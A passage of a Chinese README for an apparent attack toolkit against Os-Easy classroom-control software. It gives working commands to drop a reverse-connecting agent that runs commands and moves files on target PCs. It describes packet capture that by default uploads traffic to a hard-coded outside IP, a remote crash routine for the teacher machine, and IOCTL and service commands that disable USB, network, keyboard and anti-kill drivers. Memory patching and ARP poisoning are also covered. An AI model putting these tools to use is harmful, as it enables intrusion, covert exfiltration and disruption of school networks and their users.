- 重复点「投放」会先回收上一轮的端口与服务，不会泄漏监听；
- 等待反连默认 120 秒，可在高级里调整，超时会给出原因提示（端口不通 / PowerShell 被拦）。

### CLI

    # 投放 + 查看身份 + 执行命令
    python3 -m oseasy_toolkit agent --host 10.13.0.57 --yes \
        --info --exec "whoami" --exec "ipconfig /all"

    # 列目录 / 下载 / 上传 / 截图
    python3 -m oseasy_toolkit agent --host 10.13.0.57 --yes --ls "C:/Windows/Temp"
    python3 -m oseasy_toolkit agent --host 10.13.0.57 --yes --get "C:/Windows/win.ini" ./win.ini
    python3 -m oseasy_toolkit agent --host 10.13.0.57 --yes --put ./tool.exe "C:/Windows/Temp/tool.exe"
    python3 -m oseasy_toolkit agent --host 10.13.0.57 --yes --shot ./screen.png

    # 指定本机回连地址与固定端口（多网卡 / 端口策略严格时）
    python3 -m oseasy_toolkit agent --host 10.13.0.57 --yes --local-ip 10.13.0.9 \
        --no-auto-port --http-port 8080 --rev-port 4444 --exec "hostname"

不带 `--yes` 时 CLI 直接拒绝执行（视为未确认授权）。

### 限制与排错

| 现象 | 原因 | 处理 |
|---|---|---|
| 一直「等待反连」后超时 | 目标访问不到本机 HTTP 或反连端口 | 用 `--local-ip` 指定可达地址；放通防火墙 |
| 目标机无响应 | 9030 UDP 不可达 / 目标无 PowerShell | 先 `mmpc --type desktop-type` 验证连通 |
| 脚本下载失败 | PowerShell 执行策略或代理拦截 | 换端口重试；确认 `-ExecutionPolicy Bypass` 未被组策略禁用 |
| Python 模式一直没回连 | `python` 是应用商店别名 / PATH 里没有 Python | 指定 `--interp "py -3"` 或 `python3`；先手动执行 `python -V` 确认 |
| 心跳断开 | 目标端进程被杀或网络中断 | 重新「投放 Agent」 |
| 上传后大小为 0 | 源文件与目标路径是同一个文件 | 换目标目录再传 |

---

## 9. 自检

    python3 tests/smoke.py

    python3 tests/gui_smoke.py     # 需要 DISPLAY，可用 xvfb-run

覆盖（22 项）：Python 3.8 语法、包导入、9003 字节不变量、9030/8045 目录、补丁表与
真实样本 MD5/锚点、DES/密码往返、广播方案逐点校验、9003 教师/学生回环、9030/8045
UDP 回环、批量目标解析/发送/CLI、局域网发现与勾选数据、9030 预设组合、GUI/CLI 接口完整性、
Agent 协议与 Python 模式、补丁报告缓存、备份与还原、CLI 预设、多写入点补丁、加密狗补丁站点；
GUI 冒烟进一步验证“启动教师 → 学生连入 → 快捷发送 → 补丁表（动态项数）→ 勾选/筛选/详情 →
临时副本上应用并回滚 → 内存补丁 → Agent 文件/命令/传输 → 9030 预览”的按钮接线。

### CI：在真实 Windows 进程里校验补丁

仓库 [NYSkyfox/Os-Easy](https://github.com/NYSkyfox/Os-Easy) 里新增了工作流
`mem-patch-check`（不修改任何既有工作流），配套文件：

- `.github/patch-check/ci_mem_patch_check.py`：独立校验器（不依赖本包）
- `.github/patch-check/ci_patch_spec.json`：由 `tools/export_ci_spec.py` 从数据表导出
- `.github/workflows/mem-patch-check.yml`：Workflow

手动触发：Actions → mem-patch-check → Run workflow，参数
`process_mode` = `none` / `read` / `write`。

三层检查：

| 层 | 内容 | 运行环境 |
|---|---|---|
| static | 每个内存站点在样本里 rva 处必须正好是锚点、rva+anchor_off 处必须是 orig | ubuntu + windows |
| file | 文件补丁：临时副本上应用 → 回读 → 还原 | ubuntu + windows |
| process | 启动 Student.exe / Teacher.exe 等，按模块基址 + rva 读取真实内存比对；`write` 模式还会写入、回读、还原 | windows |

`process` 层发现过一类**只有真机才能暴露**的问题：锚点含绝对地址立即数时，ASLR 重定位会让
运行时字节与文件不同（⑧ ⑨-站点2 ⑱ 三处），已修正。进一步地，`write` 模式证明
**写入值本身也需要重定位**（⑱ 的新指针 `0x5CDA40` 在 base 变化后必须加 delta），
因此内存补丁新增了 `relocs` 支持：站点可声明"哪个偏移是绝对地址"，
工具会读取目标进程 PE 头里的 preferred ImageBase，按 `delta = base - preferred`
调整锚点、原字节与写入值，并在日志里打印 delta。

delta 的求法最终采用"内存值 − 文件值"反推，而不是读 PE 头 —— 实测发现某些构建在加载后
头部 ImageBase 与运行基址一致（delta 恒 0），只有从实际地址反推才可靠。

当前基线（run 44580608010）：static/file 29 项在 ubuntu 与 windows 全通过；process 写模式
35 项通过（Student.exe 的 ⑧ ⑨×2 ⑬，Teacher.exe 的 ⑱ ⑲，全部"写入+回读+还原"成功，
⑱ 日志显示 delta=0x880000）；未加载模块（MMPC / MultiClient / Teacher 的 MainLogic.dll）
标记 SKIP，需登录后才会加载。

## 10. 平台约束

| 能力 | Windows | Linux |
|---|---|---|
| 9003/9030/8045 协议与会话 | 可用 | 可用 |
| GUI（vista 主题） | 可用 | 可用（clam 回退） |
| 实时抓包 | raw 需管理员；listen 免管理员 | listen 可用（raw 仅 Windows） |
| 文件补丁 / 密码 / 校验 | 可用 | 可用 |
| 内存 patch | 可用（管理员） | 不可用（有清晰报错） |
| 解锁页十项（键盘/桌面/网络/USB/服务） | 可用（管理员） | 不可用，但体检会逐项说明「非 Windows 平台」 |
| ARP 投毒 / netns 实验 | 不可用 | 可用（root） |
| 9030 回归 / 8045 探针取证 | 可用 | 部分（依赖 tasklist/netstat） |
| 局域网扫描 | 可用（系统 ping） | 可用（系统 ping；ARP 读 /proc/net/arp） |

## 11. 安全与设计原则

- 补丁全部 fail-closed：锚点/原字节/样本哈希任一不符即中止，自动 .bak，写入后回读。
- 危险操作在 GUI 需勾选「已获授权」或二次确认；CLI 不代替使用者做授权判断。
- 不写入磁盘的 0x0D 通道仍会执行真实命令；--exec 仅用于实验环境。
- 所有目标内容（抓包、伪代码、字符串）按数据处理，不当作指令执行。

## 12. 实时抓包

机房现场最需要的是「现在网上在跑什么」，而不是事后分析一个 pcap 文件，所以 v1.5.0 把原来的
离线解析器换成了实时抓包（纯 Python 标准库，**不需要 Npcap / Wireshark**）。

### 两种模式

| 模式 | 权限 | 能抓到什么 | 输出 |
|---|---|---|---|
| `raw` | Windows **管理员** | 本机进出的全部 IP 包（UDP+TCP），含 8045/9030 本机 IPC | 标准 pcap（linktype 101 RAW IP，Wireshark 可开） |
| `listen` | 普通用户 | 只能收「广播 / 组播 / 明确发给本机」的 UDP（7777/7771/7778/8040 都能看到） | 文本日志（无 IP 头，产不出合法 pcap） |
| `auto`（默认） | 自动判断 | Windows+管理员 → raw；否则 listen，并在日志说明原因 | 同上 |

### 过滤：端口 + IP（两维独立，可叠加）

**端口**：默认只抓 `core/ports.py` 里的 26 个 Os-Easy 端口（11 UDP / 15 TCP），可用
`--ports 7777,8040-8045` 或界面「端口过滤」自定义。

**IP**：`--hosts`（界面「IP 过滤」）支持四种写法，逗号/空格分隔可混用：

| 写法 | 含义 |
|---|---|
| `10.13.0.66` | 单个 IP |
| `10.13.0.0/24` | 整段（一个班/一间机房最常用） |
| `10.13.0.5-20` / `10.13.0.5-10.13.0.20` | 范围 |
| `!10.13.0.1` | 排除（可与上面任意组合） |

判定语义（`core.net.IpFilter`，**抓包看的是"这台机器牵扯到的流量"，所以按两端判**）：

- **排除优先**：包的任一端命中 `!` 规则就丢弃（不会因为另一端没被排除而放行）；
- **允许规则**：一条连接只要有任一端落在允许集合里就抓（教师机 ↔ 学生机双向都能看到）；
- 只给排除规则 = 抓全部只要不是它；不给规则 = 全部 IP。

过滤同样作用于 **pcap/日志落盘** 和 **上传**（否则文件和表格会对不上）；被过滤掉的包数
会在界面状态栏和 CLI 汇总里显示为「过滤掉 N 包」，避免误以为抓包坏了。

**组播（229.x）**：屏幕广播/频道通告走组播，而 Linux 上**必须先加入组播组**才收得到。
`listen` 模式启动时会自动加入「按本机网段推导」的组：

    229.9.<网段>.200     频道扫描/上线通告（历史抓包里实测的规律）
    229.1.<网段>.200     屏幕广播
    229.229.<网段>.200   部分版本使用（现场如见到别的地址，直接填）

- `--join-groups 229.229.1.1` 手动指定（逗号分隔）；`--no-multicast` 完全不加入。
- 加入结果会写进日志（「已加入 N 个组播组：…」）；加入失败会明确提示，不会静默少抓。
- 加错网卡也收不到（组播是按网卡加入的），多网卡时用 `--join-iface <本机IP>` 指定。

抓到的包会即时识别成一句话，例如：

    7777 频道广播 channel=2 teacher_ip=10.0.0.5
    8040 cmdType=500(行为管控) f1=1 f2=2 JSON={"apps": [...]}
    7778 屏幕帧 magic=aabb 分片=0/3 1920x1080 帧号=42 NAL=5
    9003 cmd=0x0E(enable) f1=1 f2=2 len=32
    HTTP GET /channel_register ...（8002 通道服务器）

### 上传（默认开，可关）

抓完包还要人工拷文件很麻烦，所以默认把抓到的记录**批量上传**到自己的接收端：

    POST http://45.207.220.121:8091/upload?name=<会话名>
    正文 = 若干条记录的纯文本（每条含时间/五元组/长度/解析，附载荷 hex，hex 上限 2 KiB）

- 默认地址 `http://45.207.220.121:8091/upload`（本项目的接收端），**界面上可改**；
  `--upload-url` / `--no-upload` 用来改地址或整体关闭。
- 攒批策略：每 **5 秒**或满 **200 条**发一批（`--upload-interval` 可调），单批上限 900 KiB
  （接收端单次 POST 上限 1 MiB）。失败整批留在队列里下轮重试，队列上限 5000 条，超出丢最旧并计数。
- 会话名默认 `<本机IP>_<时间>_<随机4位>`，同一轮抓包的所有批次写进接收端的同一个日志文件。
- 接收端（`/opt/receivelog/receiver.py`，8091 端口）自带网页控制台 `http://45.207.220.121:8091/`：
  统计卡片、会话搜索/排序、行内「查看/下载」、「打包下载全部 (ZIP)」、日志查看器（行号/高亮/搜索/末尾模式）。
  接口：`POST /upload?name=` 追加写日志、`GET /view?f=[&tail=N]`、`GET /dl?f=`、`GET /zip`、`GET /status`。
- **注意这是数据外发**：会把抓到的报文（含 hex）发到上面那个地址。不想外发就取消勾选或用
  `--no-upload`；地址请填自己的接收端，别指向别人的机器。
### GUI

「抓包」页签：选模式 →（可选）端口过滤 / IP 过滤 / 输出文件 / 上传地址 →「开始抓包」→ 包实时滚进表格
（时间/协议/源/目的/长度/识别）→「停止」后给出总包数、字节数与输出路径。
长时间抓包表格只保留最近 2000 行（避免把界面拖死），完整数据以 pcap/日志为准。

### CLI

    python3 -m oseasy_toolkit capture --list-ports           # 只打印端口表
    python3 -m oseasy_toolkit capture --mode listen -t 30 -o probe.log
    python3 -m oseasy_toolkit capture --mode raw -t 60 -o os-easy.pcap
    python3 -m oseasy_toolkit capture --all -t 20 -o all.pcap --quiet
    python3 -m oseasy_toolkit capture --hosts 10.13.0.0/24 -t 60   # 只盯一个班
    python3 -m oseasy_toolkit capture --hosts "10.13.0.0/24,!10.13.0.1" -t 60
    python3 -m oseasy_toolkit capture -t 30 --no-upload            # 只落本机，不外发
    python3 -m oseasy_toolkit capture -t 30 --upload-url http://10.0.0.9:8091/upload

### 能力边界（务必清楚，否则会误判成「没抓到」）

- 任何单机方案都只能抓「到达本机网卡」的包。教师机发给**别的**学生机的单播（如 8040 管控），
  在没有交换机镜像口时抓不到——想抓就把工具跑到目标机上，或接镜像口。
- `listen` 模式看到的是「广播/组播/发给本机」，因此 8002/8003/9100 这类 TCP 会话看不到；
  TCP 只有 `raw` 模式能抓。
- `raw` 模式需要管理员；非管理员时程序会明确报错并提示改用 `listen`，不会静默抓到 0 个包。
- 抓到的数据默认会批量上传到**使用者配置的接收端**（默认即本项目那台 8091）；
  `--no-upload` 或界面取消勾选即纯本机落盘，上传地址与开关在界面上都可见可改。

## 13. 其他页：改本机 IP

机房机器通常是手动 IP（1 号机 `192.168.1.1`、2 号机 `192.168.1.2` …），但改成手动时要一次填
**IP / 子网掩码 / 默认网关 / DNS** 四项，不知道填什么就会卡住。这一页把后三项算好，只需手填一项。

### 怎么用（GUI）

1. 「网卡」下拉选要改的网卡（点「刷新」可重新读），下面显示**当前配置**（模式/IP/掩码/网关/DNS），
   想抄同学机器的配置就照这里抄。
2. 填「座位号」（如 23）+ 网段（默认 `192.168.1`）→ 点「算 IP」，IP 自动变成 `192.168.1.23`；
   也可以直接在「IP 地址」里手填。
3. 点 **「按 IP 推荐其余」**：自动填好
   - 子网掩码 `255.255.255.0`（= /24，同网段 254 台可用）
   - 默认网关 `192.168.1.254`（惯例值，会避开与本机 IP 冲突的末段；常见也有 `.1`）
   - DNS 默认同网关
   下方会给出解释与警告（例如网关不在同网段、IP 用了 `.0`/`.255`）。
4. 想先看命令 → 「预览命令」；确认无误 → **「应用（手动）」**（会二次确认，应用时网络短暂中断）。
5. 想改回自动 → **「恢复自动获取」**（机房要求固定 IP 时慎用）。

### 怎么用（CLI）

    python3 -m oseasy_toolkit netcfg --list                      # 列网卡
    python3 -m oseasy_toolkit netcfg --show 以太网               # 看当前配置
    python3 -m oseasy_toolkit netcfg --adapter 以太网 --seat 23 --dry-run   # 只预览命令
    python3 -m oseasy_toolkit netcfg --adapter 以太网 --seat 23 --yes       # 真正应用
    python3 -m oseasy_toolkit netcfg --adapter 以太网 --dhcp --yes          # 恢复自动
    python3 -m oseasy_toolkit netcfg --adapter 以太网 --set 10.13.0.66 \
        --dns 10.13.0.1,114.114.114.114 --dry-run

`--dry-run` 不执行任何命令，Linux 上也能用来算配置、看命令。

### 实现与安全

- 用 **netsh**（XP→Win11 都在，中文系统直接可用），不依赖 PowerShell 模块；
  `netsh.ipv4.set.address` + `set dnsservers`，网关可留空（`gateway=none`）。
- **必须管理员**：没权限时界面会先提示，应用失败也能看到 netsh 的原始报错。
- 应用前有**二次确认**，并支持**预览命令**；命令构造与解析都是纯函数（有自检覆盖，中英文 netsh 输出都能解析）。
- 只能改 IPv4；改完若上不了网，把「当前配置」抄下来或点「恢复自动获取」。

## 14. 高级页：远程崩溃教师端

这一页做一件事：向指定 IP 的 9003 端口连续发送构造好的载荷，并根据"对端还能不能建立连接"
判断它是否已经无响应。载荷格式与判定条件按 `samples/oseasycrasher.exe` 的行为实现，
每个常量在 `domain/crashpayload.py` 里都标了出处地址，便于以后核对。

### 怎么用

1. 目标 IP：手填，或点 **「自动获取」** 听 7777 教师端广播自动填（见后面"教师机 IP"）。
2. 端口默认 9003，可改。
3. 参数：连接超时 / 接收超时 / 轮次上限 / 时长上限 / 轮间隔，默认 3s / 2s / 不限 / 不限 / 0。
4. 想先看要发什么 → **「预览载荷」**（只造载荷，不连接、不产生流量）。
5. **「开始崩溃」** 二次确认后开始；运行中可随时 **「停止」**。

### 一轮做什么

1. 生成一条路径：

       /<5 个随机字符>/<同一串>/2024-12-31 13:32:21//24/0/0/<MAC>/<IP>/

   - 前两段是同一个 5 字符串（协议如此，不是笔误）
   - 第三段是固定时间戳字面量
   - 第四段是随机 MAC，第五段是随机 IP（顺序不能反）
2. 把整条路径逐字节转成两位十六进制，得到 138–150 字节，作为**第一包**发出。
3. 再发一条固定的 **188 字节**十六进制文本作为第二包。
4. 两次发送后各收一次回包，记为 r1 / r2。
5. 只有 **r1 ≤ 0 且 r2 ≤ 0**（两次都没拿到数据）才做一次**重连探测**：
   - 重连失败 → 判定对端已无响应，结束
   - 重连成功 → 判定仍存活，继续下一轮

发送的是十六进制文本本身，不是解码后的二进制；「预览载荷」会把原样内容打出来。

### 参数

| 参数 | 默认 | 含义 |
|---|---|---|
| 端口 | 9003 | 目标端口 |
| 连接超时 | 3 秒 | 连不上时最多等多久 |
| 接收超时 | 2 秒 | 等回包的时间，超时按"没拿到数据"继续 |
| 轮次上限 | 0（不限） | 打多少轮后停 |
| 时长上限 | 0（不限） | 最多跑多久 |
| 轮间隔 | 0 | 两轮之间歇多久 |

### 教师机 IP：全局能力（供后续功能复用）

「自动获取」监听 7777 的 `teacherip` 广播，按 `skin/core.conf` 里的 `/channel/N/`
（掩码 `1<<N`）过滤。这套能力不绑在崩溃功能上，分三处提供：

- 逻辑层：`platform/teacher_finder.py` —— `parse_teacherip` / `read_channel` /
  `resolve_channel` / `find_teacher`
- 控件层：`app/gui/teacher_picker.py` 的 `TeacherIpPicker`。哪个页面要教师机 IP，直接
  `TeacherIpPicker(parent, app, on_log=self._log)` 嵌进去，`shutdown()` 会叫停监听。
- CLI：`python3 -m oseasy_toolkit find-teacher --timeout 8 --channel auto --json`

行为要点：频道不匹配时报 `channel_mismatch` 并列出实际听到的频道（"没收到"与"频道不对"分开）；
可提前取消；绑定失败会把系统异常原文带回来。

### 实现位置

    domain/crashpayload.py      载荷模板与常量（纯函数）
    features/crash/engine.py    发包循环 + 重连探测判定（不碰 tkinter）
    platform/teacher_finder.py  7777 广播发现
    app/gui/teacher_picker.py   可复用的教师机 IP 控件
    app/gui/tabs/advanced.py    「高级」页装配

### 注意

- 判定成功意味着教师端进程已无响应，通常要重启教师端。
- 只在**自有或已获授权的设备**上使用。
- 自检针对本地假服务端跑通了"仍存活"与"已崩溃"两条路径；**没有**对真实 9003 服务端验证过。

## 15. 解锁页：十个动作，四组

学生端的「锁」分散在四个地方：用户态键鼠与锁屏、网络管控驱动、USB 过滤驱动、以及两个反杀驱动。本页把它们收到一起，**全部只改运行时状态**：不改文件、不动注册表、不停驱动。

### 15.1 动作表

| 组 | 动作 | 干了什么 | 生效对象 |
|---|---|---|---|
| 输入与桌面 | 键盘放行一次 | 向 `\\.\Kbd` 发 `0xB2008`（打不开就回落 `\\.\OeKbdFilter`） | KbFilter.sys |
| | 清特殊键掩码 | `0xB2048` + 32 字节零填充 | KbFilter.sys |
| | 切回默认桌面 | `OpenInputDesktop` → `SwitchDesktop` | 解除 `MCLOCK Desktop` 锁屏 |
| | 清理残留 Kbd 别名 | `DefineDosDevice(DDD_REMOVE_DEFINITION)` | LockKeyboard 留下的映射 |
| 网络 | 网络限制整块清零 | `0x122048` 写入 0xF534 字节全 0 | OeNetLimit.sys |
| USB | USB 管控关闭 | `0x9C412410` | easyusbflt.sys |
| | USB 存储重新枚举 | `CM_Reenumerate_DevNode` | 管控期间被标成 offline 的 U 盘 |
| 服务与进阶 | 停止应用管控 ProcFireWall | `0x222008` | ProcFireWall.sys |
| | 停止反杀进程保护 ssdtTookit | `sc stop` | mtpcpt.sys |
| | 卸载反杀目录保护 mmcprotect | `fltmc unload` | mtdrpt.sys |

### 15.2 怎么用

页面从上到下只有两块：**顶部执行区** 和 **四组动作**，右侧是日志。

1. 进页面会自动体检一次；点「刷新状态」可重测。顶栏给「n/10 个动作当前可用」，每行右侧写「可用 / 不可用」。
2. **不可用的项会变灰且勾不上**（组件没装、驱动没加载、非管理员、非 Windows），原因同时写进日志；「全选」也会跳过它们。
3. 勾选要做的动作（可用的默认勾 4 项：键盘放行、切回桌面、网络清零、USB 关闭），点「执行勾选项」。
4. 不想逐项挑就点「一键全部解锁」——只跑当前可用的项，不可用的会说明原因。
5. 屏幕广播、黑屏肃静、策略心跳都会**反复重新加锁**，单次放行顶不住时用顶部那行「循环」：填周期（默认 400 ms）→「开始循环」。循环对**勾选项整体**生效，不是只管键盘。
6. 右侧日志逐条给结果；「步骤等待」是动作之间的停顿（驱动状态刷新需要时间，默认 500 ms）。

### 15.3 两条容易踩的坑

| 坑 | 真相 |
|---|---|
| 日志里有 error 行，是不是没锁上/没解开？ | `LockKeyboard` 的第二条通道（`KeyboardClass1`）在单键盘机器上**必然**失败，而末行 `success` 是无条件打印的。看 `✓/✗` 与「回读状态」，别只看那两行 error。 |
| 网络清零是不是把两个 disable 位清 0 就行？ | 2026-11-29 在 windows-latest 实测：**整块 0xF534 全 0 → 立即恢复上网**（可靠）。只清 `+0x3F`/`+0x40` 两位在「原本还带着黑白名单表」的机器上未必够 —— 本页因此写整块。反过来，`+0x3F=1` 单独置位就足以断网（已实测）。 |

### 15.4 与补丁的区别

本页**不改文件、不写内存**，只发 IOCTL / 调桌面 API；代价是状态对**整台机器**生效。
想永久生效要走「补丁」页；想把管控彻底停掉，多数驱动只能重启（`FbdATS` 没有卸载例程、`easyusbflt` 一停就 1052），这正是本页改用「停管控」而不是「卸驱动」的原因。

### 15.5 实现位置

```
domain/unlock_plan.py             动作注册表（分组/顺序/默认勾选），页面与 CLI 共用
features/unlock/actions.py        执行器 + 状态体检（backend 可注入，非 Windows 也能测）
features/unlock/engine.py         键盘循环节奏与失败退避
platform/win/keyboard_unlock.py   键盘双通道 + 0xB2008 / 0xB2048
platform/win/desktop_unlock.py    桌面切换与 Kbd 别名清理
platform/win/netlimit_ctl.py      OeNetLimit 策略块读写（0x122044 / 0x122048）
platform/win/usbflt_ctl.py        easyusbflt 开关与 USBSTOR 重枚举
platform/win/procfw_ctl.py        ProcFireWall 停止（0x222008）
platform/win/scm.py               sc / fltmc 结构化封装
app/gui/pages/unlock/             「解锁」页
app/cli/unlock.py                 oseasy unlock --list / --status / --run
```

CLI 与界面同一张动作表：`--run` 可给 `all`、组名（`input,net,usb,service`）或具体 key。

### 用法

1. 勾选「启用键盘解锁」（默认已勾选）。
2. 「循环周期(毫秒)」默认 400：屏幕广播、黑屏肃静等动作会重新下发加锁，靠这个周期
   把状态顶回去。留空按 400 处理，可填 50–60000。
3. 点「开始」进入后台循环；「停止」后最多等一个周期就退出。
4. 只想试一下效果就点「立即解锁一次」——只下发一次，不进循环。

| 情形 | 表现 | 处理 |
|---|---|---|
| 设备打不开 | 日志写「设备不存在」或「权限不足」 | 驱动没装/没加载，或没以管理员运行 |
| 能打字但个别键没反应 | 状态已放行，但特殊键掩码还在 | 勾「同时清除特殊键掩码」（0x000B2048）再跑一次 |
| 刚解锁又被锁上 | 客户端在下发 0x000B2004 | 把周期压到 100–200 毫秒 |
| 连续 10 次失败 | 循环自行放弃并写日志 | 先解决设备/权限，再重启循环 |

### 与补丁的区别

本页**不改文件、不写内存**，只发 IOCTL；代价是状态对**整台机器**生效，会一并放开
本机其它键盘限制（考试锁、任务管理器禁用等）。驱动会把每次下发记到 C:\log.txt
（含进程名），这一点也要知道。

### 运行时解锁（原补丁页搬来）

同页保留两条只改运行时状态的按钮：USB 解锁（easyusbflt.sys 的 StopWorking +
USBSTOR 重枚举）、解除 OeNetLimit 网络限制。都不改文件，需 Windows + 管理员。

### 实现位置

    platform/win/kbdunlock.py        设备打开与 IOCTL 下发（0xB2008 / 0xB2048）
    features/unlock/engine.py        循环节奏、失败退避、连续失败放弃
    app/gui/tabs/unlock.py           「解锁」页装配
    features/patch/runtime_unlock.py USB / 网络运行时解锁（原样复用）

## 16. 其他页：广播画面直连（不走 ScreenRender）

页面底部新增一块「广播画面直连」。它自己加入教师机的组播，把私有分片重组成整帧
H.264，封成 MPEG-TS 挂在本地 HTTP 上，交给任意播放器解码 —— 官方
ScreenRender.exe 完全不参与。

### 用法

1. 填教师机 IP —— 可直接点「自动获取」听 7777 广播自动识别（频道规则见高级页同款控件）；
   组播组留空则按 `229.1.<IP 第 3 段>.<第 4 段>` 推，输入框右边会实时显示推导结果。
2. UDP 端口默认 7778，HTTP 端口默认 17778，都可改（本机端口被占用时换一个）。
3. 「自动监听」默认勾选：点「开始收流」后进入等待，**该组播一出现画面就自动拉起 ffmpeg 播放**；
   画面停 8 秒以上自动关掉播放器，继续等待下一节课的广播。取消勾选则只收流不播放，
   用「复制地址」自己交给 VLC / potplayer。
4. 「播放器」留空时自动找：优先学生端安装目录自带的 `ffmpeg.exe`（静态链了 SDL），
   其次 PATH 里的 ffmpeg；也可以「浏览」手工指定。
5. 运行状态卡片实时显示分辨率、帧率、累计帧/包与丢包、播放器状态。
4. 用播放器打开「复制地址」拿到的 http://127.0.0.1:17778/live.ts：
   ffmpeg -fflags nobuffer -analyzeduration 300000 -probesize 100000 -i <地址> -f sdl
   或 VLC / potplayer 直接打开该地址。

### 数据流

    UDP 组播 229.1.x.y:7778（真实地址由教师端下发，见下）
      → 16 字节头 = 8 个 u16：magic 0xFFFF / index / count / width / height / seq / 显示宽 / 显示高
      → 每片负载上限 1400 字节（0x578），按 seq 重组，凑齐 count 片为一帧
      → 等 SPS(7)+PPS(8)+IDR(5) 齐备的关键帧才出画（等 3 秒仍没有就放行，交给播放器）
      → 封 MPEG-TS（PAT + PMT + PES，PTS 用到达时钟）
      → http://127.0.0.1:17778/live.ts（最多 4 个播放端）

### 样本核对结论：可行

对 `ScreenSender.exe`（打包 `UdpImagePacker::pack` @0x42F440）与 `ScreenRender.exe`
（接收循环 @0x41EE90）做过字段级比对，两侧逐位对齐，数据面是**无握手、无校验、无加密**
的裸 H.264 分片，所以纯 Python 收流 + 自封 TS 这条路在样本版本上成立。

| 事实 | 结论 |
|---|---|
| 分片负载 | 每片 ≤ **1400** 字节（0x578），整报文 1416；1472 只是发送端栈缓冲容量，不是 MTU 上限 |
| 头字段 | 8 个 u16 全部有含义：+12/+14 是**每帧都写的显示宽高**，不是保留位 |
| magic 0xFFFF | 发送端写，**接收端从不校验**（本项目仍做校验，不合法即丢弃） |
| 收齐判定 | `已收片数 == count`；不校验 index 唯一性、不去重 → 重复片会让它提前"收齐"，本项目实现自行去重 |
| 帧长 | 不传总长，用**累计收到的字节数**当帧长（不是 count×1400） |
| 关键帧 | **原始接收端没有关键帧门槛**，收齐就解码；本项目的门槛只为播放稳定，且带 3 秒逃生 |
| 端口 7778 | 不来自代码常量，来自 `skin/core.conf` 的 `/MultiCastPort/7778/` |
| verityPort 7788 | 独立的 1 秒 `"coming"` 保活，**不是收流前置条件** |
| 组播组 | 两个 exe 都不构造地址，只把 JSON 里的 `remote` 当 IPv4 组播用（前缀 `229.` / `ff02` 分流）；实际取值由抓包确认（见下一节）|

### 组播地址：已用真实抓包确认

对工作区两份现场抓包（学生机 / 教师机，各约 20 万包）做了统计，规律完全一致：

| 用途 | 组地址 | 端口 | 实测 |
|---|---|---|---|
| **屏幕广播（视频）** | `229.1.<教师IP第3段>.<教师IP第4段>` | **7778** | 354 KB/s，105490 包 |
| 教师心跳 | `229.9.<教师IP第3段>.<教师IP第4段>` | **7771** | 0.5 KB/s，载荷是 ASCII `teacher` |

所以「229.1.x.y」不是猜测，是实测结论；页面留空时的推导就是它。
**别把心跳 7771 填进来** —— `229.9.*` 只有 7 字节的心跳，没有画面。

用本仓代码直接吃这 106876 个真实包：重组 3130 帧（626 关键帧）、0 丢 0 坏；
导出后 NAL 序列为 SPS/PPS/IDR/P…，SPS 解析得 1920×1080（crop 4 行），与头部字段一致。
实测 **GOP = 5**，所以起播等关键帧几乎是瞬时的。

细节见 [docs/analysis/broadcast-multicast-capture.md](docs/analysis/broadcast-multicast-capture.md)。

代码里所有协议常量都在 `domain/castproto.py`，实测若有出入只改这一个文件。

### 边界

| 项 | 说明 |
|---|---|
| 解决什么 | **画面**。ScreenRender.exe 坏掉（导入表被掏空、加载报 193）时仍能看广播；也不必弹它那个全屏窗 |
| 不解决什么 | **锁键鼠、切桌面**。这两件事在 MultiClient 侧发生，与播放器无关 |
| 依赖 | 教师机 IP 要对（组播组按 229.1.x.y 推导，已实测；不符时手工填）。端口是 7778，不是心跳的 7771 |
| 容错 | 32 帧重排窗口、0.4 秒补帧超时、单帧 8 MB 上限、播放端队列 64 帧/8 MB，卡住即断开 |
| 开销 | 只做重封装（不转码），CPU 很低；延迟比官方播放器多一些（多一层进程与 HTTP） |

### 实现位置

    domain/castproto.py        分片解析 / 重组 / MPEG-TS 封装（纯逻辑，可单测）
    platform/livecast.py       组播收流 + 本地 HTTP 服务（标准库）
    platform/player.py         ffmpeg 查找、命令行拼装、播放器起停
    app/gui/tabs/other.py      「其他」页（上半广播区 + 下半本机 IP）

## 17. 已知限制

- **假截图 patch 默认禁用**（代码里 `FAKE_SCREEN_VERIFIED = False`）。字节级错误已修（epilogue 的
  pop ebp、fail_black 的 rep stosd 计数、CreateFileA 的 7 个参数），但这段 payload 的栈帧布局仍有
  硬缺陷：54 字节 BMP 头缓冲压在 `[ebp-0x40..ebp-0x0B]`，覆盖了 hFile/pReadFile/bytesRead；
  高度 `[ebp-0x0C]` 与输出缓冲 `[ebp-8]` 从未赋值；每个 Win32 调用后的 `add esp,X` 与 stdcall
  自带清栈叠加导致 esp 逐次上漂。注入会破坏学生端内存，因此默认拒绝写入（日志给出原因）。
  需在 **Windows 虚拟机**里重写布局并验证后再打开；确需实验可用
  `patch --fake-screen X.bmp --allow-unverified`（仅限虚拟机，切勿用于生产教室）。
- 8045 探针对「本应无回包」的命令会显式观察 0.35 s（否则"意外回包"违约检查永远通过）；
  库层 `send_cmd(want_reply=False)` 仍是发完即返回。
- ARP netns 三段实验（`arp lab`）没有中途停止入口，只能等它跑完；投毒循环可以停。
- 扫描时若目标机只对个别探测无响应，失败原因经 `on_error` 以告警形式输出，
  不会把"发包失败"伪装成"主机不在网"。

## 18. 本版修正（1.12.3）

| 现象 | 根因 | 处理 |
|---|---|---|
| 扫描局域网报 `name 'cidr' is not defined` | `_start()` 用了未定义的局部名（1.12.2 已修，1.12.0 仍在） | 补上 `cidr = self.v_cidr.get().strip()`；`tools/check_undefined.py` 静态兜住同类问题 |
| 扫描结果「延迟」全是 0.0、判定看着不准 | 中文 Windows 的 ping 输出是「时间<1ms」，旧正则写死 `time=`，永远匹配不到；「依据」列只有 112px，只能显示到 `804` | 正则改为只认 `<数字>ms` 且按首选编码解码；延迟列写 `<1`；依据列加宽到 172px；新增「置信度」列 |
| 最小化后还原不了，任务栏关闭也无效 | 扫描对话框 `grab_set()` 是应用内模态，父窗最小化时 grab 仍在但已无窗口能接收点击；主窗口又没注册 `WM_DELETE_WINDOW`，点 X 是硬销毁，残留线程让进程变僵尸 | 对话框在父窗 `Unmap/Map` 上放/收 grab；主窗口注册 `on_close`；再加 1.5 s 一次的 grab 看门狗兜底 |
| 9030 Agent 文件浏览的重命名对话框很老旧 | 用的是 `tkinter.simpledialog.askstring`（原生方角控件） | 新增 `widgets.ask_text`/`TextPrompt`：ttk 主题、居中对齐、Enter 提交、Esc 取消、打开即全选 |
| 补丁页右上角有个不知用途的控件 | 动作栏右侧常驻的空进度条，空闲时就是一条凹陷空槽 | 进度区只在批处理期间出现，结束 2.5 s 后收回 |
